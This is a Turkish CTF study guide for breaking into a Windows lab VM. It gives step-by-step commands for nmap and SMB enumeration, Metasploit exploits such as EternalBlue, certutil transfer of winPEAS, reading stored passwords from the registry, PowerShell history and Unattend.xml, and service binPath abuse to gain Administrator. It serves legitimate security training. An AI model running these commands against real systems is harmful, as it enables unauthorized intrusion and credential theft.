# Windows Sanal Makine — CTF El Rehberi

Sana Windows kurulu bir sanal makine verilir. Onu açar, Kali'den bulur, içeri girer ve `Administrator` olursun. Flag'ler genellikle kullanıcıların `Desktop` klasöründedir.

> **Bu rehberdeki örnek adresler:** Hedef makine `10.0.2.5`, Kali `10.0.2.4`. Komutlarda bunları kendi adreslerinle değiştir.
>
> Yalnızca yarışmanın verdiği makineye dokun. Makine Linux ise [VM_Linux rehberine](VM_Linux.md) geç.

## Sırayla yap

- [ ] [1. Makineyi aç ve bul](#1-makineyi-aç-ve-bul)
- [ ] [2. Açık kapılara bak](#2-açık-kapılara-bak)
- [ ] [3. Makineye gir](#3-makineye-gir)
- [ ] [4. Birinci flag'i al](#4-birinci-flagi-al)
- [ ] [5. Administrator ol](#5-administrator-ol)

## Ne görüyorsun?

Takıldığın yerdeki satırı bul.

**Dışarıdayım:**

| Gördüğün | Git |
|---|---|
| Mavi ekran, açılmıyor, çok yavaş | [1](#1-makineyi-aç-ve-bul) |
| Windows giriş ekranı parola istiyor | Normaldir. Kali'den bul → [1](#1-makineyi-aç-ve-bul) |
| nmap "Host seems down" diyor | Komuta `-Pn` ekle → [2](#2-açık-kapılara-bak) |
| 445 açık | Sürüm eskiyse (7, XP, 2008) → [Bilindik sürümler](#bilindik-sürümler). Değilse paylaşımlara bak → [2.1](#21-dosya-paylaşımı-445) |
| 80 veya 8080 açık | Önce siteye bak → [VM_Linux, web adımları](VM_Linux.md#41-web-sitesi-varsa) |
| Paylaşımda bir dosya buldum | İndir, oku. İçinde parola ara → [2.1](#21-dosya-paylaşımı-445) |
| Kullanıcı adı ve parola buldum | [3](#3-makineye-gir) |
| Sitede komut çalıştırabiliyorum | [Reverse shell, Windows](ReverseShell.md#35-windows) |

**İçerideyim:**

| Gördüğün | Git |
|---|---|
| `meterpreter >` | [4](#4-birinci-flagi-al), sonra `getsystem` → [5.1](#51-önce-otomatik-dene) |
| `C:\>` veya `PS C:\>` | [4](#4-birinci-flagi-al) |
| "Access is denied" | Yetkin az → [5](#5-administrator-ol) |
| `nt authority\system` | En yetkili sensin, bütün flag'leri oku |

## 1. Makineyi aç ve bul

| | VirtualBox | VMware |
|---|---|---|
| `.ova` aç | `File > Import Appliance` | `File > Open` (hata verirse `Retry`) |
| Ağ (Kali **ve** hedef aynı) | `NAT Network` | `NAT` |

VirtualBox'ta NAT Network kurmayı ve diğer dosya türlerini açmayı [VM_Linux rehberi, Bölüm 1-2](VM_Linux.md#1-makineyi-aç) anlatır.

| Sorun | Çözüm |
|---|---|
| Mavi ekran | Diski `SATA` yerine `IDE` denetleyiciye bağla (veya tersi) |
| Çok yavaş | Belleği en az 4 GB yap |
| `Ctrl+Alt+Del` gerekiyor | VirtualBox: `Sağ Ctrl + Del`. VMware: `Ctrl+Alt+Insert` |

**IP adresini bul:**

```bash
ip a
sudo netdiscover -r 10.0.2.0/24
```

Sonu `.1`, `.2`, `.3`, `.254` olanlar ve Kali'nin kendisi hedef değildir.

## 2. Açık kapılara bak

```bash
nmap -Pn -sV 10.0.2.5
```

Sen bakarken başka bir terminalde hepsini tarat:

```bash
nmap -Pn -sC -sV -p- 10.0.2.5
```

`-Pn` yazmayı unutma, yoksa nmap "makine kapalı" diyebilir.

| Kapı | Ne? | İlk ne yap? |
|---|---|---|
| 21 | FTP | `ftp 10.0.2.5` → kullanıcı `anonymous`, parola boş → `ls`, `get dosya` |
| 23 | Telnet | `telnet 10.0.2.5` → karşılama yazısını oku, bulduğun parolayı dene |
| 80, 443, 8080 | Web sitesi | **Tarayıcıda aç:** `http://10.0.2.5` → [VM_Linux, web adımları](VM_Linux.md#41-web-sitesi-varsa) |
| 139, 445 | Dosya paylaşımı | [2.1](#21-dosya-paylaşımı-445) |
| 3389 | Uzak masaüstü | Parola bulunca bağlan → [3](#3-makineye-gir) |
| 5985 | Uzak komut satırı | Parola bulunca bağlan → [3](#3-makineye-gir) |

### Bilindik sürümler

CTF makinelerinde sık çıkar. Metasploit'te dene ([nasıl?](#31-metasploit-ile)):

| Gördüğün | Metasploit'te ara |
|---|---|
| Windows 7, Server 2008 ve 445 açık | `search ms17_010_eternalblue` |
| Windows XP, Server 2003 ve 445 açık | `search ms08_067` |
| `HttpFileServer httpd 2.3` | `search rejetto_hfs_exec` |
| `Icecast` | `search icecast_header` |
| Tomcat ve parolasını buldun | `search tomcat_mgr_upload` |

445 için gerçekten açık var mı, önce kontrol et:

```bash
nmap -Pn -p445 --script 'smb-vuln*' 10.0.2.5
```

`VULNERABLE` yazıyorsa dene.

### 2.1. Dosya paylaşımı (445)

```bash
smbclient -L //10.0.2.5 -N
smbclient //10.0.2.5/PAYLASIM -N
```

İçeride `ls`, `cd klasor`, `get dosya` yaz. `ADMIN$`, `C$`, `IPC$` her makinede vardır; **bunların dışındakilere** bak.

## 3. Makineye gir

| Elindeki | Yap |
|---|---|
| Eski sürüm | [3.1. Metasploit](#31-metasploit-ile), olmazsa [VM_Linux, searchsploit](VM_Linux.md#52-searchsploit-ile) |
| Sitede komut çalıştırabiliyorum veya dosya yükleyebiliyorum | [Reverse shell](ReverseShell.md#35-windows) |
| Parola ve 5985 açık | `evil-winrm -i 10.0.2.5 -u kullanici -p 'parola'` |
| Parola ve 3389 açık | `xfreerdp3 /v:10.0.2.5 /u:kullanici /p:'parola' /cert:ignore` |
| Parola ama hangisi bilmiyorum | `nxc smb 10.0.2.5 -u kullanici -p 'parola'` → `[+]` görürsen parola doğru |

Araçlar yoksa: `sudo apt install evil-winrm freerdp3-x11 netexec`

**Parolayı nerede bulurum?** Paylaşımdaki dosyalarda, FTP'de, web sitesinde, sayfanın kaynak kodunda.

### 3.1. Metasploit ile

Örnek: Windows 7 ve 445 açık.

```text
msfconsole
search ms17_010_eternalblue
use 0
set RHOSTS 10.0.2.5
set LHOST 10.0.2.4
run
```

- `RHOSTS` hedefin, `LHOST` Kali'nin adresidir.
- `meterpreter >` yazısını görünce içeridesin. `shell` yazarsan Windows komut satırına geçersin.
- İlk denemede olmazsa hedefi yeniden başlat, bir kez daha dene.

## 4. Birinci flag'i al

Bundan sonraki komutlar hedef Windows'ta yazılır.

```text
whoami
dir C:\Users
dir /s /b C:\Users\*flag* C:\Users\*user.txt C:\Users\*root.txt
type C:\Users\ali\Desktop\user.txt
```

`dir /s /b` hata verirse önce `cmd` yaz.

`whoami` sonucu `nt authority\system` ise zaten en yetkili kullanıcısın; 5. bölümü atla, bütün flag'leri oku.

## 5. Administrator ol

### 5.1. Önce otomatik dene

**`meterpreter >` ekranındaysan** iki kolay yol var:

```text
getsystem
run post/multi/recon/local_exploit_suggester
```

- `getsystem` başarılı olursa `shell` yaz, `whoami` ile kontrol et.
- İkincisi işe yarayabilecek exploit'leri listeler. `appears to be vulnerable` yazanları sırayla dene: `background`, `use EXPLOIT_ADI`, `set SESSION 1`, `set LHOST 10.0.2.4`, `run`

**winPEAS:** Makineyi senin yerine tarar, açıkları kırmızı gösterir. **Yarışmadan önce** [bu sayfadan](https://github.com/peass-ng/PEASS-ng/releases) `winPEASx64.exe` dosyasını indir.

Kali'de, dosyanın olduğu klasörde:

```bash
python3 -m http.server 8000
```

Hedef Windows'ta:

```text
cd C:\Users\Public
certutil -urlcache -f http://10.0.2.4:8000/winPEASx64.exe wp.exe
wp.exe
```

`evil-winrm` ile bağlandıysan daha kolayı: `upload winPEASx64.exe`, sonra `.\winPEASx64.exe`

Çok uzun çıktı verir. **Kırmızı** yazılara odaklan:

| winPEAS'te gördüğün | Yap |
|---|---|
| `DefaultPassword`, `AutoLogon` | Parolayı al, Administrator için dene |
| `cmdkey`, `Stored credentials` | [5.2](#52-elle-bak), 2. satır |
| `PSReadLine`, PowerShell geçmişi | Dosyayı oku, parola ara |
| `SeImpersonatePrivilege` | Google: `SeImpersonatePrivilege potato ctf` |
| `Unquoted Service Path`, `modifiable service` | [5.3](#53-değiştirilebilen-servis) |
| `AlwaysInstallElevated` | Metasploit: `search always_install_elevated` |

### 5.2. Elle bak

winPEAS çalışmadıysa sırayla:

| | Komut | Ne arıyorsun? |
|---|---|---|
| 1 | `whoami /all` | `Administrators` grubu veya `SeImpersonatePrivilege` |
| 2 | `cmdkey /list` | `Administrator` görünüyorsa: `runas /savecred /user:Administrator cmd.exe` |
| 3 | `reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"` | `DefaultPassword` satırı |
| 4 | `type C:\Users\ali\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt` | Daha önce yazılmış komutlar ve parolalar |
| 5 | `type C:\Windows\Panther\Unattend.xml` | Kurulumdan kalan parola |
| 6 | `dir C:\` | Alışılmadık klasör: `backup`, `scripts`, `temp` |
| 7 | `net user` | Diğer kullanıcılar |

4. satırda `ali` yerine kendi kullanıcını yaz. "Bulunamadı" hatası normaldir, sonrakine geç.

**Parola bulduysan** hemen Administrator için dene. Kali'de:

```bash
evil-winrm -i 10.0.2.5 -u Administrator -p 'parola'
```

### 5.3. Değiştirilebilen servis

winPEAS bir servisin değiştirilebildiğini söylediyse, servise root flag'ini kopyalatabilirsin. `SERVIS` yerine winPEAS'te gördüğün adı yaz:

```text
sc.exe config SERVIS binPath= "cmd.exe /c copy C:\Users\Administrator\Desktop\root.txt C:\Users\Public\root.txt"
sc.exe stop SERVIS
sc.exe start SERVIS
type C:\Users\Public\root.txt
```

- `Access is denied` derse bu yol kapalıdır, başka yola geç.
- `start` satırı hata verse bile dosya kopyalanmış olabilir, son satırı yine de dene.

**Administrator oldun mu?** Son flag'i al:

```text
type C:\Users\Administrator\Desktop\root.txt
```

## Takıldım

- [ ] nmap'i `-Pn -p-` ile çalıştırdım.
- [ ] Paylaşımlara parolasız baktım, içindeki her dosyayı okudum.
- [ ] Web sitesini tarayıcıda gezdim.
- [ ] nmap'teki her program adını ve sürümünü Google'da `exploit` kelimesiyle arattım.
- [ ] Bulduğum her parolayı her kullanıcıda denedim.
- [ ] PowerShell geçmişine ve `cmdkey /list` çıktısına baktım.
- [ ] Makine bozulduysa snapshot'a döndüm.

> PİTO EduBounty — CTF El Rehberi. `bash` kutuları Kali'de, 4. ve 5. bölümdeki diğer kutular hedef Windows'ta yazılır.
